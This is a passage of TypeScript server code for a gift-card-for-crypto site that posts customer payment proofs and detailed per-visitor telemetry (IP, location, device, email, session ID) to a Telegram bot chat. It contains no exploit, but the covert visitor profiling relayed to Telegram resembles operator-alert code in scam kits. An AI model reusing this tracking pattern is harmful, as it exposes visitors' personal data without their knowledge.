  htmlCaption += `<b>🔑 Transaction ID / Hash:</b> <code>${escapeHtml(txHash)}</code>\n`;
  htmlCaption += `<b>⚡ Status:</b> ${escapeHtml(status)}\n`;
  htmlCaption += `\n<b>⏰ Timestamp:</b> ${new Date().toUTCString()}`;

  let plainCaption = `💳 NEW PAYMENT PROOF / TX HASH SUBMITTED\n\n`;
  plainCaption += `Order ID: ${orderId}\n`;
  plainCaption += `Gift Card: ${cardName}\n`;
  plainCaption += `Order Total: ${amountStr} ${cryptoStr}\n`;
  plainCaption += `Customer Email: ${customer}\n`;
  if (proof.cryptoCurrency) plainCaption += `Crypto Asset: ${proof.cryptoCurrency}\n`;
  plainCaption += `Deposit Wallet: ${wallet}\n`;
  plainCaption += `Transaction ID / Hash: ${txHash}\n`;
  plainCaption += `Status: ${status}\n`;
  plainCaption += `\nTimestamp: ${new Date().toUTCString()}`;

  const safeHtmlCaption = htmlCaption.length > 1000 ? htmlCaption.slice(0, 990) + '\n...' : htmlCaption;
  const safePlainCaption = plainCaption.length > 1000 ? plainCaption.slice(0, 990) + '\n...' : plainCaption;

  // 1. Send attached photo screenshot if present
  if (proof.receiptImage && proof.receiptImage.trim().length > 0) {
    const sentPhoto = await sendSinglePhoto(
      botToken,
      chatId,
      proof.receiptImage.trim(),
      safeHtmlCaption,
      safePlainCaption,
      `payment_proof_${orderId}`
    );
    if (sentPhoto) {
      console.log(`[Telegram Service] ✅ Payment screenshot photo posted to Telegram chat ${chatId}!`);
      return { success: true };
    }
  }

  // 2. Text message fallback (guarantees alert delivery even if photo fails/times out)
  try {
    const res = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: safeHtmlCaption,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
      }),
      signal: AbortSignal.timeout(4500),
    });
    const data = (await res.json()) as any;
    if (data.ok) {
      console.log(`[Telegram Service] ✅ Payment proof text alert posted to Telegram chat ${chatId}!`);
      return { success: true };
    }

    const fallbackRes = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: safePlainCaption,
        disable_web_page_preview: true,
      }),
      signal: AbortSignal.timeout(4500),
    });
    const fallbackData = (await fallbackRes.json()) as any;
    if (fallbackData.ok) {
      console.log(`[Telegram Service] ✅ Payment proof plain text alert posted to Telegram!`);
      return { success: true };
    } else {
      console.warn('[Telegram Service] Telegram API alert notice:', fallbackData.description || fallbackData);
      return { success: false, message: fallbackData.description || 'Telegram alert failed' };
    }
  } catch (err: any) {
    console.error('[Telegram Service] Network error in payment alert:', err?.message || err);
    return { success: false, message: 'Temporary notification delivery interruption.' };
  }
}

export interface TelegramVisitorData {
  id: string;
  sessionId?: string | null;
  ip: string;
  country?: string | null;
  region?: string | null;
  city?: string | null;
  timezone?: string | null;
  landingPath: string;
  fullUrl?: string | null;
  referrer?: string | null;
  language?: string | null;
  languages?: string | null;
  browser?: string | null;
  os?: string | null;
  deviceType?: string | null;
  screen?: string | null;
  viewport?: string | null;
  platform?: string | null;
  userEmail?: string | null;
  userAgent?: string | null;
  createdAt?: string | null;
}

/**
 * Sends an instant Telegram notification with full visitor arrival telemetry.
 */
export async function sendTelegramVisitorAlert(
  visitor: TelegramVisitorData
): Promise<{ success: boolean; message?: string }> {
  const { botToken, chatId } = await resolveTelegramConfig();

  if (!botToken || !chatId) {
    return { success: false, message: 'Telegram Bot Token or Chat ID not configured.' };
  }

  const locationParts = [visitor.city, visitor.region, visitor.country].filter(
    (v) => v && String(v).trim().length > 0
  );
  const locationStr = locationParts.length > 0 ? locationParts.join(', ') : 'Unknown';
  const deviceParts = [visitor.deviceType, visitor.os, visitor.browser].filter(Boolean);
  const deviceStr = deviceParts.length > 0 ? deviceParts.join(' · ') : 'Unknown Device';
  const screenStr = [visitor.screen, visitor.viewport ? `Viewport ${visitor.viewport}` : null]
    .filter(Boolean)
    .join(' · ');
  const langTzStr = [visitor.language, visitor.timezone].filter(Boolean).join(' · ') || 'Unknown';
  const referrerStr = visitor.referrer?.trim() || 'Direct / Bookmarked';
  const pageStr = visitor.fullUrl?.trim() || visitor.landingPath || '/';
  const userStr = visitor.userEmail?.trim() || 'Guest Visitor';
  const timeStr = visitor.createdAt ? new Date(visitor.createdAt).toUTCString() : new Date().toUTCString();

  let htmlText = `<b>👁️ NEW VISITOR ARRIVED ON ALLCARDSTATUS</b>\n\n`;
  htmlText += `<b>🌐 Page:</b> <code>${escapeHtml(visitor.landingPath || '/')}</code>\n`;
  if (pageStr !== visitor.landingPath) {
    htmlText += `<b>🔗 URL:</b> ${escapeHtml(pageStr)}\n`;
  }
  htmlText += `<b>↩️ Referrer:</b> ${escapeHtml(referrerStr)}\n`;
  htmlText += `<b>📍 Location:</b> ${escapeHtml(locationStr)}\n`;
  htmlText += `<b>🛰️ IP Address:</b> <code>${escapeHtml(visitor.ip || 'Unknown')}</code>\n`;
  htmlText += `<b>📱 Device:</b> ${escapeHtml(deviceStr)}\n`;
  if (screenStr) htmlText += `<b>🖥️ Screen:</b> ${escapeHtml(screenStr)}\n`;
  htmlText += `<b>🗣️ Language / TZ:</b> ${escapeHtml(langTzStr)}\n`;
  htmlText += `<b>👤 Account:</b> ${escapeHtml(userStr)}\n`;
  if (visitor.sessionId) htmlText += `<b>🆔 Session:</b> <code>${escapeHtml(visitor.sessionId)}</code>\n`;
  htmlText += `\n<b>⏰ Arrived:</b> ${escapeHtml(timeStr)}`;

  let plainText = `👁️ NEW VISITOR ARRIVED ON ALLCARDSTATUS\n\n`;
  plainText += `Page: ${visitor.landingPath || '/'}\n`;
  plainText += `URL: ${pageStr}\n`;
  plainText += `Referrer: ${referrerStr}\n`;
  plainText += `Location: ${locationStr}\n`;
  plainText += `IP Address: ${visitor.ip || 'Unknown'}\n`;
  plainText += `Device: ${deviceStr}\n`;
  if (screenStr) plainText += `Screen: ${screenStr}\n`;
  plainText += `Language / TZ: ${langTzStr}\n`;
  plainText += `Account: ${userStr}\n`;
  if (visitor.sessionId) plainText += `Session: ${visitor.sessionId}\n`;
  plainText += `\nArrived: ${timeStr}`;

  try {
    const res = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: htmlText.slice(0, 3900),
        parse_mode: 'HTML',
        disable_web_page_preview: true,
      }),
      signal: AbortSignal.timeout(4500),
    });
    const data = (await res.json()) as any;
    if (data.ok) {
      return { success: true };
    }

    const fallbackRes = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: plainText.slice(0, 3900),
        disable_web_page_preview: true,
      }),
      signal: AbortSignal.timeout(4500),
    });
    const fallbackData = (await fallbackRes.json()) as any;
    return fallbackData.ok
      ? { success: true }
      : { success: false, message: fallbackData.description || 'Failed to notify Telegram' };
  } catch {
    return { success: false, message: 'Temporary visitor alert interruption.' };
  }
}

